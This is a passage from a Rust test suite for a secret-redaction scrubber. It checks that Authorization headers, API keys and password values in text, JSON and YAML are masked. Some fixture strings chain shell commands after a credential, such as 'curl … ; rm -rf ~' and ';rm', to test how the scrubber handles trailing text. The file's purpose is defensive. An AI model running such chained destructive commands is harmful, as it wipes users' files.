            "Authorization: Digest response=@\\t\\tSignature=SECRETSIG99 echo TAIL",
            8152,
        ),
        (
            "Authorization: AWS4-HMAC-SHA256 Credential=@\\tSignature=SECRETSIG99 echo TAIL",
            8152,
        ),
        (
            "Authorization: Digest realm=\"r\"\n\\tq=@, response=SECRETSIG99 echo TAIL",
            8150,
        ),
        (
            "Authorization: Digest realm=\"r\"\r\n\\tq=@, response=SECRETSIG99 echo TAIL",
            8149,
        ),
        (
            "Authorization: AWS4-HMAC-SHA256 Credential=c\n\\tq=@, Signature=SECRETSIG99 echo TAIL",
            8146,
        ),
    ];

    /// B71 fix round 10 (review 13, C1/C2): the two repros mask the whole line. Fails on
    /// e7a95f4d, which leaves `\tSignature=SECRETSIG99 echo TAIL` (C1) and the folded
    /// `\n\tq=…, response=SECRETSIG99 echo TAIL` line (C2) visible.
    #[test]
    fn b71_fix10_review13_repros_mask_to_line_end() {
        for (shape, n) in [
            (0, 8172),
            (1, 8170),
            (2, 8170),
            (3, 8160),
            (4, 8160),
            (5, 8160),
        ] {
            let tpl = FIX10_SHAPES[shape].0;
            let input = tpl.replace('@', &"a".repeat(n));
            assert_eq!(
                pattern_scrub(&input),
                "Authorization: [REDACTED:auth-header]",
                "n={n} {tpl:.50}"
            );
        }
    }

    /// B71 fix round 10: exact output for every pad across the cap. Below the cap the list
    /// mask keeps `echo TAIL` (as on e7a95f4d); from the cap on, the line is masked.
    #[test]
    fn b71_fix10_cap_offset_sweep_exact_output() {
        for (tpl, cap_from) in FIX10_SHAPES {
            for n in [5, 1000].into_iter().chain(8100..=8250) {
                let input = tpl.replace('@', &"a".repeat(n));
                let want = if n < cap_from {
                    "Authorization: [REDACTED:auth-header] echo TAIL"
                } else {
                    "Authorization: [REDACTED:auth-header]"
                };
                assert_eq!(pattern_scrub(&input), want, "n={n} {tpl:.50}");
            }
        }
    }

    /// B71 fix round 10: [`gap`] and the cap checks share [`gap_scan`]. A gap that runs into
    /// the slice end (blanks, a `\t` run, a lone `\`, a partial or bare line break) is open,
    /// and so is a cut name after it; a complete gap keeps the parser's length.
    #[test]
    fn b71_fix10_gap_scan_reads_the_parser_gap() {
        for (b, want) in [
            (&br" \tx"[..], (3, false)),
            (br"\t\tx", (4, false)),
            (b"\n\\tx", (3, false)),
            (b"\r\n\\t\\tx", (6, false)),
            (b"\nx", (0, false)),
            (br" \t", (3, true)),
            (br"\t\", (2, true)),
            (b"\\", (0, true)),
            (b" \r", (1, true)),
            (br" \r\", (1, true)),
            (b"\n\\t", (3, true)),
            (b"", (0, true)),
        ] {
            assert_eq!(gap_scan(b), want, "{:?}", String::from_utf8_lossy(b));
            assert_eq!(gap(b), want.0);
        }
        assert!(ends_in_partial_name(br"a=1\tSig", 3));
        assert!(ends_in_partial_name(br"a=1\t\", 3));
        assert!(ends_in_partial_name(b"a=1\n\\tq", 3));
        assert!(!ends_in_partial_name(br"a=1\tSig=2", 3));
        assert!(!ends_in_partial_name(b"a=1 ;x", 3));
    }

    /// B71 fix round 12: the review 15 C1 and review 17 C1/C2/C3 rows. chela#44 rule A: the
    /// outer key in the credential set owns the chain (a quoted string after an inner `=` is
    /// part of it), so no inner value shows and the tail stays. Round 2: an outer quoted
    /// value that an inner quote closes early joins what is glued after it, so one marker.
    #[test]
    fn b71_fix12_chained_key_rows_mask_the_chain() {
        for (input, want) in [
            // Review 15 C1.
            (
                "x token=password='hunter2;x' tail",
                "x token=[REDACTED:auth-param] tail",
            ),
            (
                r#"api_token=password="SECRETVALUE12""#,
                "api_token=[REDACTED:auth-param]",
            ),
            (
                r#"x token=password=\"SECRETVALUE12\" tail"#,
                "x token=[REDACTED:auth-param] tail",
            ),
            // Review 17 C1.
            (
                "x token=apikey='abc password='SECRETVALUE12' tail",
                "x token=[REDACTED:auth-param] tail",
            ),
            (
                r#"x api_token=secret="unterminated client_secret="SECRETVALUE12" tail"#,
                "x api_token=[REDACTED:auth-param] tail",
            ),
            // Review 17 C2.
            (
                r#"x token=a=pwd=password="SECRETVALUE12" tail"#,
                "x token=[REDACTED:auth-param] tail",
            ),
            (
                "x secret=token=secret=password='SECRETVALUE12' tail",
                "x secret=[REDACTED:auth-param] tail",
            ),
            (
                r#"api_key=x=secret=passwd=\"SECRETVALUE12\" tail"#,
                "api_key=[REDACTED:auth-param] tail",
            ),
            // Review 17 C3.
            (
                r#"token="abc password="SECRETVALUE12" tail"#,
                "token=[REDACTED:auth-param] tail",
            ),
            (
                r#"x_pwd="abc' password="SECRETVALUE12" tail"#,
                "x_pwd=[REDACTED:auth-param] tail",
            ),
            (
                r#"x token=\"abc password=\"SECRETVALUE12\" tail"#,
                "x token=[REDACTED:auth-param] tail",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
            let one = scrub_one_line(input);
            assert!(!one.contains("SECRET") && !one.contains("hunter2"), "{one}");
        }
        // The header rows: the B71 unknown-scheme rule masks the whole list.
        for input in [
            r#"Authorization: Weird token=password="SECRETVALUE12" tail"#,
            "Authorization: Weird token=apikey='abc password='SECRETVALUE12' tail",
            r#"Authorization: Weird token=a=pwd=password="SECRETVALUE12" tail"#,
            r#"Authorization: Weird secret="a password="SECRETVALUE12" tail"#,
        ] {
            assert_eq!(
                pattern_scrub(input),
                "Authorization: [REDACTED:auth-header] tail",
                "{input}"
            );
            assert!(!scrub_one_line(input).contains("SECRET"), "{input}");
        }
    }

    /// B71 fix round 12: every outer key × inner key × quote style × tail. chela#44 rule A:
    /// the outer key owns the whole chain, the inner quoted string included (main left an
    /// inner `pwd`/`token` value visible), and the tail stays.
    #[test]
    fn b71_fix12_chained_key_sweep_masks_the_chain() {
        let outers = [
            "token",
            "api_token",
            "secret",
            "pwd",
            "db.secret",
            "apikey",
            "x-api_key",
        ];
        let inners = [
            "password",
            "passwd",
            "db_password",
            "client_secret",
            "access_token",
            "x-signature",
            "pwd",
            "token",
        ];
        for outer in outers {
            for inner in inners {
                for (open, close) in [("'", "'"), ("\"", "\""), (r#"\""#, r#"\""#)] {
                    for tail in ["", " tail", "; echo ok"] {
                        let input = format!("x {outer}={inner}={open}SECRET;VALUE12{close}{tail}");
                        let want = format!("x {outer}=[REDACTED:auth-param]{tail}");
                        assert_eq!(pattern_scrub(&input), want, "{input}");
                    }
                }
            }
        }
    }

    /// W3-B (chela#1377): a second `Authorization`-family header on the same line is masked
    /// too; main leaves its token visible because the first capture ran to the line end.
    #[test]
    fn w3b_second_auth_header_on_one_line_is_masked() {
        let filler = "word ".repeat(1500);
        let cases = [
            (
                "Authorization: Bearer AAAAsecret1111 Authorization: Bearer BBBBsecret2222"
                    .to_string(),
                "Authorization: [REDACTED:auth-header] Authorization: [REDACTED:auth-header]"
                    .to_string(),
            ),
            (
                "Proxy-Authorization: Basic AAAAsecret1111 Authorization: Bearer BBBBsecret2222 tail"
                    .to_string(),
                "Proxy-Authorization: [REDACTED:auth-header] Authorization: [REDACTED:auth-header] tail"
                    .to_string(),
            ),
            (
                "x-api-key: KEYsecret1111 authorization: Bearer BBBBsecret2222 private-token: CCCCsecret3333".to_string(),
                "x-api-key: [REDACTED:auth-header] authorization: [REDACTED:auth-header] private-token: [REDACTED:auth-header]".to_string(),
            ),
            (
                r#"Authorization: Bearer AAAAsecret1111 Authorization: "BBBBsecret2222" tail"#
                    .to_string(),
                r#"Authorization: [REDACTED:auth-header] Authorization: "[REDACTED:auth-header]" tail"#
                    .to_string(),
            ),
            (
                r#"{"h": "Authorization: Bearer AAAAsecret1111 Authorization: Bearer BBBBsecret2222"}"#
                    .to_string(),
                r#"{"h": "Authorization: [REDACTED:auth-header] Authorization: [REDACTED:auth-header]"}"#
                    .to_string(),
            ),
            (
                format!("Authorization: Bearer AAAAsecret1111 {filler}Authorization: Bearer BBBBsecret2222"),
                format!("Authorization: [REDACTED:auth-header] {filler}Authorization: [REDACTED:auth-header]"),
            ),
            (
                "Authorization: required Authorization: Bearer BBBBsecret2222".to_string(),
                "Authorization: required Authorization: [REDACTED:auth-header]".to_string(),
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input:.90}");
        }
        assert_eq!(
            scrub_one_line(
                "Authorization: Bearer AAAAsecret1111 Authorization: Bearer BBBBsecret2222"
            ),
            "Authorization: [REDACTED:auth-header] Authorization: [REDACTED:auth-header]"
        );
    }

    /// W3-B review 1 (codex I2): a header keyword that straddles the end of the first
    /// header's bounded capture is still recognised (one monotonic scan of the output).
    #[test]
    fn w3b_header_keyword_across_capture_boundary() {
        // The first value starts at 15 and its capture ends 8193 bytes later, at 8208.
        for cut in 1..12 {
            let pad = "w ".repeat((8208 - cut - 15 - 9) / 2);
            let head = format!("Authorization: Bearer A {pad}");
            let input = format!(
                "{head}{}Authorization: Bot SECRETvalue12",
                " ".repeat(8208 - cut - head.len())
            );
            assert_eq!(input.find("Authorization: Bot"), Some(8208 - cut));
            let out = pattern_scrub(&input);
            assert!(
                !out.contains("SECRETvalue12"),
                "cut={cut} {:?}",
                &out[out.len() - 60..]
            );
            assert!(
                !scrub_one_line(&input).contains("SECRETvalue12"),
                "cut={cut}"
            );
        }
    }

    /// W3-B (chela#1387): an unknown one-word scheme followed by a bare token masks the
    /// token, at any length; over the cap it fails closed to the line end. Main masks the
    /// scheme word, so the token is its own marker.
    #[test]
    fn w3b_unknown_scheme_bare_token_is_masked() {
        let long = "A".repeat(9000);
        let cases = [
            (
                "Authorization: Weird abcDEF0123456789".to_string(),
                "Authorization: [REDACTED:auth-header] [REDACTED:auth-header]".to_string(),
            ),
            (
                "Authorization: MyScheme s3cr3t echo TAIL".to_string(),
                "Authorization: [REDACTED:auth-header] [REDACTED:auth-header] echo TAIL"
                    .to_string(),
            ),
            (
                "x-api-key: Custom-Scheme ab/cd+ef.gh_ij~kl; echo TAIL".to_string(),
                "x-api-key: [REDACTED:auth-header] [REDACTED:auth-header]; echo TAIL".to_string(),
            ),
            (
                format!("Proxy-Authorization: Weird {long} echo TAIL\nnext line"),
                "Proxy-Authorization: [REDACTED:auth-header] [REDACTED:auth-header]\nnext line"
                    .to_string(),
            ),
            (
                "Authorization: Bearer A x-api-key: Weird abcDEF0123456789".to_string(),
                "Authorization: [REDACTED:auth-header] x-api-key: [REDACTED:auth-header]"
                    .to_string(),
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input:.90}");
        }
        for input in [
            "Authorization: Weird abcDEF0123456789",
            "Authorization: Weird abcDEF0123456789\nnext Authorization: Weird zzzQQQ987654321",
        ] {
            let out = scrub_one_line(input);
            assert!(!out.contains("abcDEF0123456789"), "{out}");
            assert!(!out.contains("zzzQQQ987654321"), "{out}");
        }
        // Kept as on main: a `name=` list without a credential, a URL after the value, a
        // status word, and the pinned prose.
        for (input, want) in [
            (
                "The authorization: approved status=completed",
                "The authorization: [REDACTED:auth-header] status=completed",
            ),
            (
                "curl -H Authorization:x https://h.invalid; rm -rf ~",
                "curl -H Authorization:[REDACTED:auth-header] https://h.invalid; rm -rf ~",
            ),
            (
                "Authorization: missing token",
                "Authorization: missing token",
            ),
            (
                "x-api-key: abc123 required",
                "x-api-key: [REDACTED:auth-header] required",
            ),
            (
                "Authorization: Bearer abcdefghijklmnopqr echo TAIL",
                "Authorization: [REDACTED:auth-header] echo TAIL",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
    }

    /// W3-B (chela#1376): JSON and YAML `password` values are masked, the key stays.
    #[test]
    fn w3b_json_yaml_password_values_are_masked() {
        for (input, want) in [
            (
                r#"{"password":"hunter2hunter2"}"#,
                r#"{"password":[REDACTED:auth-param]}"#,
            ),
            (
                r#"{"password" : "hunter2"}"#,
                r#"{"password" : [REDACTED:auth-param]}"#,
            ),
            (
                r#"{\"password\":\"hunter2\"}"#,
                r#"{\"password\":[REDACTED:auth-param]}"#,
            ),
            (
                "{'password': 'hunter2'}",
                "{'password': [REDACTED:auth-param]}",
            ),
            ("password: hunter2", "password: [REDACTED:auth-param]"),
            ("PASSWORD: Hunter2", "PASSWORD: [REDACTED:auth-param]"),
            (
                "  passwd: correct horse battery # rotate",
                "  passwd: [REDACTED:auth-param] # rotate",
            ),
            ("password: a:b=c#d", "password: [REDACTED:auth-param]"),
            ("password: pässwörd", "password: [REDACTED:auth-param]"),
            (
                r"password: abc\nuser: bob",
                r"password: [REDACTED:auth-param]\nuser: bob",
            ),
            (
                r#"{"password": 12345678, "user": "bob"}"#,
                r#"{"password": [REDACTED:auth-param], "user": "bob"}"#,
            ),
            (
                "password: abc && user.token: xyz",
                "password: [REDACTED:auth-param] user.token: xyz",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        assert_eq!(
            scrub_one_line(r#"{"password":"hunter2hunter2"}"#),
            r#"{"password":[REDACTED:auth-param]}"#
        );
        // No value: empty, null, `~`, a path, a comparison. A value on the next line is a value
        // since chela#66 (see `f66_password_value_on_the_next_line_is_masked`).
        for kept in [
            "password:",
            "Enter password: ",
            r#"password: """#,
            "password: null",
            r#"{"password": null}"#,
            "password: ~",
            "let p = Password::new(x);",
            "password = 'x'",
            "password: # set later",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// W3-B review 1 (Sonnet M1): a plain YAML scalar holds quotes after its first
    /// character; the value runs on to its line end, not to the inner quote.
    #[test]
    fn w3b_yaml_password_value_keeps_inner_quotes() {
        for (input, want) in [
            (
                "password: it's-a-secret-123",
                "password: [REDACTED:auth-param]",
            ),
            (
                r#"password: p@ss"word123"#,
                "password: [REDACTED:auth-param]",
            ),
            (
                "password: x'y\"z # note\nnext",
                "password: [REDACTED:auth-param] # note\nnext",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
    }

    /// W3-B (chela#1376, review 1 Sonnet M3): the key is exact on both sides: a
    /// password-type key (with a `_`/`-`/`.` prefix) is masked, a longer word is not, also
    /// with a credential-length value.
    #[test]
    fn w3b_password_key_is_exact() {
        for (input, want) in [
            ("db_password: hunter2", "db_password: [REDACTED:auth-param]"),
            ("user.passwd: x1", "user.passwd: [REDACTED:auth-param]"),
            ("X-Password: abc", "X-Password: [REDACTED:auth-param]"),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        for kept in [
            "passwords: abcdefgh12345",
            "passwords_total: 1234567890",
            "password_hint: remember-the-dog",
            "password_policy: strict-policy-v2",
            "passwordx: hunter2hunter2",
            "passwd_file: /etc/shadow-copy",
            "mypassword: hunter2hunter2",
            "max_password_len: 88888888",
            "max_token: reached-the-limit-of-the-model",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// W3-B review 1 (Sonnet I2): the new rules run after main's passes, so text main's
    /// later (line-joining) pass masks stays masked. Each row is a reviewer repro whose
    /// secret main's `scrub_one_line` hides and the round-1 head left visible.
    #[test]
    fn w3b_new_rules_keep_mains_joined_pass() {
        for input in [
            "refresh_token=authorization=Q Authorization: Bot\nSECRETVALUE123456",
            "password=authorization=x Authorization: Digest\nusername=\"u\", response=\"SECRETVALUE123456\"",
            "access_token=authorization=M x-api-key =SECRETVALUE123456",
            "passwd:authorization=null\tp=SECRETVALUE123456\npassword=x",
            "password: x && user.token: \n\"SECRETVALUE123456XYZ\"",
            "password: x Bearer\nSECRETVALUE123456XYZ",
            "Authorization: Weird Bearer\nSECRETVALUE123456XYZ",
            "Authorization: Bearer AAAAsecret1111 x-api-key: Basic\nSECRETVALUE123456XYZ",
        ] {
            let out = scrub_one_line(input);
            assert!(!out.contains("SECRETVALUE123456"), "{input:?} -> {out}");
            assert_eq!(scrub_one_line(&out), out, "fixed point: {input:?}");
        }
    }

    /// W3-B review 1 (Sonnet I1, codex M3): a YAML value reads each blank run once. The work
    /// counter is deterministic, so a quadratic rescan fails here regardless of timing.
    #[test]
    fn w3b_yaml_value_scan_work_is_linear() {
        for (head, unit) in [
            ("password: a", " "),
            ("password: a", "\t"),
            ("password: a", " b"),
            ("password: a", "  b  c"),
            ("password: a", " name"),
        ] {
            for n in [1024, 65536] {
                let text = format!("{head}{}", unit.repeat(n));
                let (_, work) = yaml_value_scan(text.as_bytes(), 10);
                assert!(work <= 4 * text.len(), "{head:?}+{unit:?}x{n}: {work}");
            }
        }
    }

    /// W3-B review 1 (codex L4): main's auth-header pattern is byte-identical, and the
    /// anchored head is built from the same definition.
    #[test]
    fn w3b_auth_header_head_is_shared() {
        assert_eq!(
            PATTERNS[AUTH_HEADER].0,
            r#"(?i)\b(?:authorization|proxy-authorization|x-api-key|private-token)\\?["']?\s*(?:=>|[:=])(?:\s|\\[rnt])*\\?(?P<q>["'])?(?P<s>[^\s"'\\][^"'\\\r\n]{0,8192})"#
        );
        assert!(header_head().as_str().starts_with("^(?:(?i)"));
        assert!(!header_head().as_str().contains("8192"));
    }

    /// W3-B: the new paths scrub in linear time, with the ratio bounds of
    /// `b71_scheme_paths_scrub_in_linear_time`.
    #[test]
    fn w3b_new_paths_scrub_in_linear_time() {
        use std::time::{Duration, Instant};
        let shapes = [
            ("", "Authorization: Bearer abc "),
            ("", "x-api-key: k authorization: Basic b "),
            ("Authorization: Weird ", "A"),
            ("", "{\"password\":\"abc\"},"),
            ("", "password: abc "),
            ("password: a", " "),
            ("password: a", "\t"),
        ];
        // chela#74: the bounds were 16x/8x with no slack and one sample at 256 KiB, and a
        // loaded host measured 16.3x. The ratios are unchanged and there is still no slack;
        // `scales_linearly` keeps minimums over several rounds instead. The first failing
        // shape ends the loop.
        let mut slow = Vec::new();
        for (head, unit) in shapes {
            let time = |bytes: usize| {
                let text = format!("{head}{}", unit.repeat(bytes / unit.len()));
                let start = Instant::now();
                let _ = pattern_scrub(&text);
                start.elapsed()
            };
            if let Err(fail) = scales_linearly(time, 16 * 1024, 128 * 1024, 16) {
                slow.push((head, unit, fail));
                break;
            }
            if let Err(fail) = scales_linearly(time, 64 * 1024, 256 * 1024, 8) {
                slow.push((head, unit, fail));
                break;
            }
        }
        // An unknown scheme with a 1 MiB token: one bounded pass (the ratio rows above
        // already cover the many-header shapes, which are the costly ones).
        let token = format!("Authorization: Weird {}", "A".repeat(1024 * 1024));
        let start = Instant::now();
        assert_eq!(
            pattern_scrub(&token),
            "Authorization: [REDACTED:auth-header] [REDACTED:auth-header]"
        );
        assert!(
            start.elapsed() < Duration::from_secs(30),
            "{:?}",
            start.elapsed()
        );
        assert_eq!(slow, Vec::new());
    }

    /// W3-B review 2 (codex I2, Sonnet M1): only markers the scrub emitted are opaque. A
    /// `[REDACTED:` the input already held (with or without `]`) is plain text, so the new
    /// rules still mask what follows it.
    #[test]
    fn w3b_planted_marker_does_not_hide_new_rules() {
        for (input, secrets) in [
            (
                "[REDACTED:x Authorization: Bearer AAAAsecret1111 Authorization: Bearer BBBBsecret2222",
                &["AAAAsecret1111", "BBBBsecret2222"][..],
            ),
            (
                "Authorization: Bearer AAAAsecret1111 [REDACTED:y Authorization: Bearer BBBBsecret2222 z] w",
                &["AAAAsecret1111", "BBBBsecret2222"][..],
            ),
            (
                "[REDACTED: password: hunter2hunter2 and {\"password\":\"hunter3hunter3\"}",
                &["hunter2hunter2", "hunter3hunter3"][..],
            ),
            ("[REDACTED:y password: BBBBsecret2222] w", &["BBBBsecret2222"][..]),
        ] {
            for out in [pattern_scrub(input), scrub_one_line(input)] {
                for secret in secrets {
                    assert!(!out.contains(secret), "{input:?} -> {out}");
                }
            }
        }
    }

    /// W3-B review 2: an emitted marker stays opaque across `scrub_one_line` passes, also when
    /// the sanitizer shifts it (a dropped zero-width space before it): the unknown-scheme
    /// token after main's marker is still found.
    #[test]
    fn w3b_emitted_markers_carry_across_passes() {
        let out = scrub_one_line("\u{200B}x\u{200B}: Authorization: Weird abcDEF0123456789");
        assert_eq!(
            out,
            "x: Authorization: [REDACTED:auth-header] [REDACTED:auth-header]"
        );
        let spans = pattern_spans("a\u{200B}b Authorization: Weird abcDEF0123456789 c");
        let text = "a\u{200B}b Authorization: Weird abcDEF0123456789 c";
        assert_eq!(
            replace_spans(text, spans),
            "a\u{200B}b Authorization: [REDACTED:auth-header] [REDACTED:auth-header] c"
        );
    }

    /// W3-B review 2 (codex I1): a header name is taken whole and only on a name boundary of
    /// the original text, so `proxy-authorization` is never cut to its `authorization`
    /// suffix, and a longer name ending in a supported one is not a header.
    #[test]
    fn w3b_compound_header_names() {
        for (input, want) in [
            (
                "Proxy-Authorization: Bearer AAAAsecret1111 Proxy-Authorization: Bearer BBBBsecret2222 t",
                "Proxy-Authorization: [REDACTED:auth-header] Proxy-Authorization: [REDACTED:auth-header] t",
            ),
            (
                "X-Api-Key: Bot AAAAsecret1111 Proxy-Authorization: Bot BBBBsecret2222 X-API-KEY: CCCCsecret3333; t",
                "X-Api-Key: [REDACTED:auth-header] Proxy-Authorization: [REDACTED:auth-header] X-API-KEY: [REDACTED:auth-header]; t",
            ),
            (
                "Authorization: Bearer A my-authorization: Bot BBBBsecret2222",
                "Authorization: [REDACTED:auth-header] my-authorization: Bot BBBBsecret2222",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        assert_eq!(
            next_header_name(b"x proxy-authorization: v", 0, Rules::New),
            Some((2, 19))
        );
        assert_eq!(
            next_header_name(b"x proxy-authorization: v", 3, Rules::New),
            None
        );
        assert_eq!(
            next_header_name(
                b"a_authorization: b-x-api-key: (private-token:",
                0,
                Rules::New
            ),
            Some((31, 13))
        );
    }

    /// W3-B review 2 (codex M4): inside a YAML value only `name:` with a blank (or the line
    /// end) after the `:` starts a new key; `=` and `a:b` stay in the value.
    #[test]
    fn w3b_yaml_key_needs_a_blank_after_the_colon() {
        for (input, want) in [
            ("password: a b=c d", "password: [REDACTED:auth-param]"),
            ("password: x key:val y", "password: [REDACTED:auth-param]"),
            ("password: x user= bob", "password: [REDACTED:auth-param]"),
            (
                "password: abc user: bob",
                "password: [REDACTED:auth-param] user: bob",
            ),
            (
                "password: abc user:\nnext",
                "password: [REDACTED:auth-param] user:\nnext",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
    }

    /// W3-B review 2 (codex M3): the whole `password:` pass reads each byte a bounded number
    /// of times, rejected candidates included (deterministic counter).
    #[test]
    fn w3b_password_spans_work_is_linear() {
        for (head, unit) in [
            ("", "a,password: %zz"),
            ("", "x\"password\": %zz,"),
            ("password: ", "%q password:x "),
            ("", "password: null,password: ~ "),
        ] {
            for n in [256, 8192] {
                let text = format!("{head}{}", unit.repeat(n));
                let (_, work) = password_spans(&text, |_| false);
                assert!(
                    work <= 4 * text.len(),
                    "{unit:?}x{n}: {work} for {}",
                    text.len()
                );
            }
        }
    }

    // ---- chela#66 / #67 / #54: structural rules (block values, escaped breaks, marker bytes) ----

    const SEC: &str = "Zq8Zq8Zq8Zq8Zq8Zq8Zq8Zq8";

    /// `secret` is hidden on both producer paths and the one-line result is a fixed point.
    fn hidden(input: &str, secret: &str) {
        for out in [pattern_scrub(input), scrub_one_line(input)] {
            assert!(!out.contains(secret), "{input:?} -> {out:?}");
            assert!(out.contains("[REDACTED:"), "{input:?} -> {out:?}");
        }
        // A fixed point up to a marker's label: a marker main wrote (`auth`) is read again as
        // a header's value and may be renamed (`auth-header`), and then it stays.
        let once = scrub_one_line(input);
        let twice = scrub_one_line(&once);
        let plain = |t: &str| t.replace("[REDACTED:auth-header]", "[REDACTED:auth]");
        assert_eq!(plain(&twice), plain(&once), "fixed point {input:?}");
        assert_eq!(scrub_one_line(&twice), twice, "fixed point {input:?}");
    }

    /// chela#66: a YAML block scalar under a credential key is masked through its dedent, as
    /// real lines, CRLF lines and JSON-escaped lines; the lines after the block stay.
    #[test]
    fn f66_block_scalar_under_a_credential_key_is_masked_to_the_dedent() {
        for key in [
            "password",
            "db_password",
            "secret",
            "client_secret",
            "api_key",
            "token",
        ] {
            for ind in ["|", ">", "|-", ">+", "|2", "| # note"] {
                for br in ["\n", "\r\n"] {
                    let real = format!("{key}: {ind}{br}  {SEC}{br}  more {SEC}2{br}next: ok");
                    for out in [pattern_scrub(&real), scrub_one_line(&real)] {
                        assert!(!out.contains("Zq8"), "{real:?} -> {out:?}");
                    }
                    assert!(pattern_scrub(&real).ends_with("next: ok"), "{real:?}");
                    // The same text as one JSON string: the break is two characters.
                    let esc = real.replace("\r\n", "\\r\\n").replace('\n', "\\n");
                    let esc = format!("{{\"out\":\"{esc}\"}}");
                    for out in [pattern_scrub(&esc), scrub_one_line(&esc)] {
                        assert!(!out.contains("Zq8"), "{esc:?} -> {out:?}");
                    }
                    assert!(pattern_scrub(&esc).contains("next: ok"), "{esc:?}");
                }
            }
        }
        // A list entry: the block is more indented than the key's own column.
        let seq = format!("- password: |\n    {SEC}\n  other: kept");
        hidden(&seq, SEC);
        assert!(pattern_scrub(&seq).ends_with("other: kept"));
    }

    /// chela#66: a password value on the line after its key (indented, or at the key's own
    /// indent for a bare scalar) is masked; the next key, a comment and prose stay.
    #[test]
    fn f66_password_value_on_the_next_line_is_masked() {
        hidden(&format!("password:\n  {SEC}\nnext: ok"), SEC);
        hidden(&format!("password:\n\n  {SEC}\nnext: ok"), SEC);
        hidden(&format!("password:\r\n  {SEC}\r\nnext: ok"), SEC);
        hidden(&format!("db_password:\n{SEC}\nnext: ok"), SEC);
        hidden(&format!(r#"{{"o":"password:\n  {SEC}\nnext: ok"}}"#), SEC);
        assert!(pattern_scrub(&format!("password:\n  {SEC}\nnext: ok")).ends_with("next: ok"));
        for stays in [
            "password:\nnext: ok",
            // A nested mapping or a list is masked whole since chela#440 (#377), see
            // `p40_nested_yaml_under_a_credential_key_is_masked`.
            "password:\n# a comment\nnext: ok",
            "password:\n---\nnext: ok",
            "Enter your password:\nthen click go",
            "password:",
            "password:\n",
            "token:\nnext: ok",
            "secrets:\n  db: x",
        ] {
            assert_eq!(pattern_scrub(stays), stays, "{stays:?}");
        }
    }

    /// chela#67: a header after a JSON-escaped line break is masked like one after a real one.
    #[test]
    fn f67_header_after_an_escaped_break_is_masked() {
        for br in ["\\n", "\\r\\n", "\\r", "\n", "\r\n"] {
            for h in [
                "X-Api-Key",
                "authorization",
                "Proxy-Authorization",
                "Private-Token",
            ] {
                hidden(&format!(r#"{{"o":"x{br}{h}: {SEC}"}}"#), SEC);
                hidden(&format!("x{br}{h}: Basic {SEC} tail"), SEC);
            }
        }
        let out = pattern_scrub(&format!(r#"{{"o":"x\r\nX-Api-Key: {SEC}\nnext: kept"}}"#));
        assert!(out.contains("X-Api-Key: [REDACTED:auth-header]"), "{out}");
        assert!(out.contains("next: kept"), "{out}");
    }

    /// chela#67: the bare token after an unknown scheme is masked whatever its punctuation
    /// (`,` `:` and `=` padding); a URL or a command after a one-word value is not a token.
    #[test]
    fn f67_unknown_scheme_token_with_punctuation_is_masked() {
        for tok in [
            format!("{SEC},more"),
            format!("a:{SEC}"),
            format!("{SEC}:{SEC}"),
            format!("{SEC},{SEC}:x"),
            format!("{SEC}=="),
            format!("{SEC}="),
        ] {
            hidden(&format!("Authorization: Foo {tok}"), SEC);
            hidden(&format!("x-api-key: Weird {tok} && echo done"), SEC);
            assert!(
                pattern_scrub(&format!("Authorization: Foo {tok} && echo done"))
                    .ends_with("&& echo done")
            );
        }
        for stays in [
            "curl -H Authorization:x https://h.invalid; rm -rf ~",
            "Authorization: Foo https://h.invalid/path",
            "Authorization: Foo name=value",
        ] {
            assert!(
                pattern_scrub(stays)
                    .contains(&stays[stays.find("http").unwrap_or(stays.len() - 5)..]),
                "{stays:?}"
            );
        }
    }

    /// chela#54: a marker exempts its own bytes and nothing glued to it. Bytes after a
    /// marker-shaped prefix stay masked; a marker alone, or followed by a blank, is untouched.
    #[test]
    fn f54_marker_text_exempts_only_its_own_bytes() {
        for input in [
            format!("password=[REDACTED:auth-param]{SEC}"),
            format!("client_secret=[REDACTED:x]{SEC}"),
            format!("Authorization: [REDACTED:auth-header]{SEC}"),
            format!("x-api-key: [REDACTED:auth-header]{SEC}"),
            format!("x-api-key: [REDACTED:auth-header][REDACTED:auth-header]{SEC}"),
            format!("curl -H 'Authorization: [REDACTED:auth-header]{SEC}'"),
            format!(r#"{{"x-api-key":"[REDACTED:auth-header]{SEC}"}}"#),
        ] {
            hidden(&input, SEC);
        }
        for same in [
            "password=[REDACTED:auth-param]",
            "password=[REDACTED:auth-param] tail",
            "password=[REDACTED:auth-param];rm",
            "Authorization: [REDACTED:auth-header] https://h.invalid -d x",
            r#"{"x-api-key":"[REDACTED:auth-header]"}"#,
        ] {
            assert_eq!(pattern_scrub(same), same, "{same:?}");
            assert_eq!(scrub_one_line(same), same, "{same:?}");
        }
    }

    /// A tiny seeded generator (xorshift64*): the planted credentials of every new shape are
    /// hidden on both producer paths, whatever the surrounding noise.
    #[test]
    fn f66_random_planted_credentials_are_never_visible() {
        let mut state: u64 = 0x6667_5400_0000_0001;
        let mut next = move |n: usize| {
            state ^= state >> 12;
            state ^= state << 25;
            state ^= state >> 27;
            (state.wrapping_mul(0x2545_F491_4F6C_DD1D) >> 33) as usize % n
        };
        let pick = |n: usize, xs: &[&'static str]| xs[n % xs.len()];
        for case in 0..3000 {
            let secret = format!("Zq8{case:05}Pw{}", "k7".repeat(1 + next(4)));
            let br = pick(next(8), &["\n", "\r\n", "\\n", "\\r\\n"]);
            let noise = pick(next(8), &["", "x ", "{\"o\":\"", "- ", "  ", "a,b "]);
            let input = match next(5) {
                0 => {
                    let key = pick(
                        next(8),
                        &["password", "db_password", "secret", "api_key", "token"],
                    );
                    let ind = pick(next(8), &["|", ">", "|-", ">+", "|2"]);
                    let pad = " ".repeat(3 + next(3));
                    format!("{noise}{key}: {ind}{br}{pad}{secret}{br}{pad}{secret}x{br}next: ok")
                }
                1 => {
